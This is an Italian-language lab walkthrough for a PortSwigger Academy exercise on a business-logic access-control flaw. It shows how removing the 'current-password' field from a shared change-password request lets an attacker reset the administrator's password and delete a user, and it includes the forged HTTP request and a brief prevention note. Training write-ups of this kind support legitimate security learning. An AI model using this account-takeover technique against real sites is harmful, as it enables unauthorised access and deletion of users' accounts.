# Lab 07 — Isolamento debole su endpoint dual-use

![Status: Solved](../assets/badges/Status-Solved.svg)
![Platform: PortSwigger Academy](../assets/badges/Platform-PortSwigger_Academy.svg)
![Category: Business Logic](../assets/badges/Category-business-logic.svg)
![Difficulty: Practitioner](../assets/badges/Difficulty-Practitioner.svg)

**Italiano** · [English](../en/business-logic/07-weak-isolation-on-dual-use-endpoint.md) · [Indice del modulo](README.md) · [Indice generale](../README.md) · [Cheatsheet](../cheatsheets/)

| Campo | Dettaglio |
| :--- | :--- |
| **Stato** | Completato |
| **Livello** | Practitioner |
| **Tempo effettivo** | 3 min 12 s |
| **Note sessione** | Rimosso controllo password corrente; cambio diretto password di administrator |
| **Strumento** | Burp Suite (Repeater) |
| **Classe** | Broken Access Control / Logic Flaw (CWE-285, CWE-840) |

## Sintesi

`POST /my-account/change-password` era usato sia dagli utenti sia dagli
admin. Se mancava `current-password`, il server pensava che la richiesta
arrivasse da un admin. Ho tolto quel parametro, ho cambiato `username` da
`wiener` ad `administrator`, ho messo una password mia e dal pannello admin
ho eliminato `carlos`.

## Meccanismo e Attacco

- **Osservazione:** il server cambiava la password anche senza quella attuale.
- **Setup:** in Repeater, su `POST /my-account/change-password`, ho tolto
  `current-password`, ho messo `username=administrator` e la stessa password
  in `new-password-1` e `new-password-2`. Poi login come `administrator` ed
  eliminato `carlos` da `/admin`.

```http
POST /my-account/change-password HTTP/2
Host: <lab-id>.web-security-academy.net
Cookie: session=<session-cookie>
Content-Type: application/x-www-form-urlencoded

csrf=<csrf-token>&username=administrator&new-password-1=<nuova-password>&new-password-2=<nuova-password>

# Flusso successivo:
# 1. Login come administrator con <nuova-password>
# 2. Accesso a /admin -> Delete carlos
```

## Prevenzione e Note VDP

- Tenere separati il cambio password dell'utente e il reset fatto
  dall'admin, e controllare ruolo e identità dalla sessione, mai da un
  parametro che c'è o non c'è.
